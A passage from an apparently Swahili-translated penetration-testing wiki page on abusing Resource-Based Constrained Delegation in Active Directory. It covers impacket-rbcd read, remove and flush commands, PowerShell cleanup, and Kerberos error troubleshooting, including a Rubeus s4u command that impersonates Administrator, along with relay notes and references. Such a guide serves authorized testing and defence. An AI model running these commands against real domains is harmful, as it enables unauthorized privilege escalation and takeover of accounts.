impacket-rbcd -delegate-to 'VICTIM$' -action read 'domain.local/jdoe:Summer2025!'
```

### <span class="translation-source-anchor" id="cleanup--reset-rbcd"></span>Usafishaji / kuweka upya RBCD

- PowerShell (futa sifa):

```powershell
Set-ADComputer $targetComputer -Clear 'msDS-AllowedToActOnBehalfOfOtherIdentity'
# Or using the friendly property
Set-ADComputer $targetComputer -PrincipalsAllowedToDelegateToAccount $null
```

- Impacket:

```bash
# Remove a specific principal from the SD
impacket-rbcd -delegate-to 'VICTIM$' -delegate-from 'FAKE01$' -action remove 'domain.local/jdoe:Summer2025!'
# Or flush the whole list
impacket-rbcd -delegate-to 'VICTIM$' -action flush 'domain.local/jdoe:Summer2025!'
```

## <span class="translation-source-anchor" id="kerberos-errors"></span>Hitilafu za Kerberos

- **`KDC_ERR_ETYPE_NOTSUPP`**: Hii inamaanisha kuwa Kerberos imesanidiwa kutotumia DES au RC4, nawe unatoa heshi ya RC4 pekee. Ipe Rubeus angalau heshi ya AES256 (au uipe heshi za RC4, AES128 na AES256). Mfano: `[Rubeus.Program]::MainString("s4u /user:FAKECOMPUTER /aes256:CC648CF0F809EE1AA25C52E963AC0487E87AC32B1F71ACC5304C73BF566268DA /aes128:5FC3D06ED6E8EA2C9BB9CC301EA37AD4 /rc4:EF266C6B963C0BB683941032008AD47F /impersonateuser:Administrator /msdsspn:CIFS/M3DC.M3C.LOCAL /ptt".split())`
- **`KDC_ERR_S_PRINCIPAL_UNKNOWN`** wakati wa `-self` kwa mtumiaji wa kawaida: huenda mkuu anayekabidhi hana **SPN**. Jaribu tena **hatua ya mwisho** kama **`S4U2Self+U2U`** badala ya `S4U2Self` ya kawaida.<sup>[[10]](#references)</sup>
- **`KDC_ERR_ETYPE_NOSUPP`** wakati wa **RBCD isiyo na SPN**: DC za hivi karibuni zinaweza kukataa njia ya **RC4-HMAC** inayolazimishwa, ambayo inahitajika kwa mbinu ya `S4U2Self+U2U` + ubadilishaji wa ufunguo wa kipindi. Badala yake, jaribu njia ya kawaida ya RBCD **inayotegemea SPN** kwa kutumia AES.<sup>[[10]](#references)[[15]](#references)</sup>
- **`KRB_AP_ERR_SKEW`**: Hii inamaanisha kuwa muda kwenye kompyuta ya sasa unatofautiana na ule wa DC, na Kerberos haifanyi kazi ipasavyo.
- **`preauth_failed`**: Hii inamaanisha kuwa jina la mtumiaji na heshi zilizotolewa hazifanyi kazi kuingia. Huenda umesahau kuweka "$" ndani ya jina la mtumiaji ulipokuwa unatengeneza heshi (`.\Rubeus.exe hash /password:123456 /user:FAKECOMPUTER$ /domain:domain.local`)
- **`KDC_ERR_BADOPTION`** wakati wa S4U2Proxy: Angalia vizuizi vya ukabidhi wa akaunti inayoigwa, alama ya forwardable ya tiketi ya ushahidi, na kama KCD ya kawaida au kifafanuzi cha RBCD cha lengwa kinaruhusu hatua hii. Hili ni **hitilafu ya sera ya ukabidhi ya KDC**, si jaribio la kubaini kama huduma lengwa inafanya kazi au kama mtumiaji ana ruhusa ya kufikia programu. SPN lengwa ambayo haijasajiliwa kwa kawaida husababisha **`KDC_ERR_S_PRINCIPAL_UNKNOWN`** badala yake.<sup>[[21]](#references)[[22]](#references)</sup>

## <span class="translation-source-anchor" id="notes-relays-and-alternatives"></span>Vidokezo, relay na njia mbadala

- Unaweza pia kuandika SD ya RBCD kupitia AD Web Services (ADWS) ikiwa LDAP imechujwa. Tazama:


{{#ref}}
adws-enumeration.md
{{#endref}}

- Minyororo ya relay ya Kerberos mara nyingi huishia kwenye RBCD ili kupata SYSTEM ya ndani kwa hatua moja. Tazama mifano ya vitendo ya mwanzo hadi mwisho:


{{#ref}}
../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md
{{#endref}}

- Ikiwa usaini wa LDAP/ufungamanishaji wa chaneli **umezimwa** na unaweza kuunda akaunti ya mashine, zana kama **KrbRelayUp** zinaweza kurusha tena uthibitishaji wa Kerberos ulioshurutishwa kwenda LDAP, kuweka `msDS-AllowedToActOnBehalfOfOtherIdentity` kwa akaunti yako ya mashine kwenye kitu cha kompyuta lengwa, na mara moja kuiga **Administrator** kupitia S4U ukiwa nje ya mashine.<sup>[[8]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [Kumtumia Mbwa Mkia: Kutumia Vibaya Ukabidhi wenye Vizuizi Unaotegemea Rasilimali ili Kushambulia Active Directory](https://eladshamir.com/2019/01/28/Wagging-the-Dog.html)
- [2] [Neno Jingine kuhusu Ukabidhi – harmj0y](https://blog.harmj0y.net/redteaming/another-word-on-delegation/)
- [3] [Ukabidhi wenye Vizuizi wa Kerberos Unaotegemea Rasilimali: Kutwaa Udhibiti wa Kitu cha Kompyuta](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/resource-based-constrained-delegation-ad-computer-object-take-over-and-privilged-code-execution#modifying-target-computers-ad-object)
- [4] [Netwrix – Matumizi Mabaya ya Ukabidhi wenye Vizuizi Unaotegemea Rasilimali](https://netwrix.com/en/resources/blog/resource-based-constrained-delegation-abuse/)
- [5] [Kerberos iliua kikoa: Muhtasari wa Kerberos kwa madhumuni ya mashambulizi](https://posts.specterops.io/kerberosity-killed-the-domain-an-offensive-kerberos-overview-eb04b1402c61)
- [6] [Impacket rbcd.py (rasmi)](https://github.com/fortra/impacket/blob/master/examples/rbcd.py)
- [7] [Karatasi ya haraka ya Linux yenye sintaksia ya hivi karibuni](https://tldrbins.github.io/rbcd/)
- [8] [0xdf – HTB Bruno (utiaji sahihi wa LDAP umezimwa → upelekaji upya wa Kerberos kwa RBCD)](https://0xdf.gitlab.io/2026/02/24/htb-bruno.html)
- [9] [Synacktiv - Kuchunguza RBCD katika vikoa na misitu tofauti](https://www.synacktiv.com/en/publications/exploring-cross-domain-cross-forest-rbcd.html)
- [10] [Synacktiv - Kuchunguza RBCD katika vikoa na misitu tofauti: sehemu ya 2](https://www.synacktiv.com/en/publications/exploring-cross-domain-cross-forest-rbcd-part-2.html)
- [11] [Tawi la Synacktiv la Impacket - cross_forest_rbcd](https://github.com/synacktiv/impacket/tree/cross_forest_rbcd)
- [12] [Microsoft Learn - Muhtasari wa ugawaji wa Kerberos wenye vikwazo](https://learn.microsoft.com/en-us/windows-server/security/kerberos/kerberos-constrained-delegation-overview)
- [13] [Microsoft Open Specifications - S4U2Self katika vikoa tofauti](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-sfu/f35b6902-6f5e-4cd0-be64-c50bbaaf54a5)
- [14] [Vipimo Vilivyo Wazi vya Microsoft - SamrChangePasswordUser](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-samr/9699d8ca-e1a4-433c-a8c3-d7bebeb01476)
- [15] [Microsoft Learn - Kutambua na kurekebisha matumizi ya RC4 katika Kerberos](https://learn.microsoft.com/en-us/windows-server/security/kerberos/detect-remediate-rc4-kerberos)
- [16] [Microsoft Open Specifications – Maelezo ya S4U2Proxy](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-sfu/bde93b0e-f3c9-4ddf-9cd5-e9c237331c90)
- [17] [James Forshaw - Kutumia vibaya RBCD kwa kutumia akaunti ya kawaida ya mtumiaji](https://www.tiraniddo.dev/2022/05/exploiting-rbcd-using-normal-user.html)
- [18] [Hunter Wade - Kutumia vibaya ugawaji wenye vikwazo bila mpito wa itifaki dhidi ya akaunti zisizo na SPN](https://hunio.org/security/abusing-constrained-delegation-without-protocol-transition-against-spn-less-accounts/)
- [19] [Sprocket Security - Kutumia vibaya ugawaji wenye vikwazo bila mpito wa itifaki dhidi ya akaunti zisizo na SPN](https://www.sprocketsecurity.com/blog/abusing-constrained-delegation-without-protocol-transition-against-spn-less-accounts)
- [20] [Impacket PR #2324 - S4U2Proxy yenye U2U](https://github.com/fortra/impacket/pull/2324)
- [21] [Microsoft MS-SFU - Kutumia ServicesAllowedToSendForwardedTicketsTo](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-sfu/6d76bf10-3c48-4e14-9992-df1bd456455e)
- [22] [Microsoft Learn - Kuwasha kumbukumbu za matukio ya Kerberos](https://learn.microsoft.com/en-us/troubleshoot/windows-server/active-directory/enable-kerberos-event-logging)


{{#include ../../banners/hacktricks-training.md}}
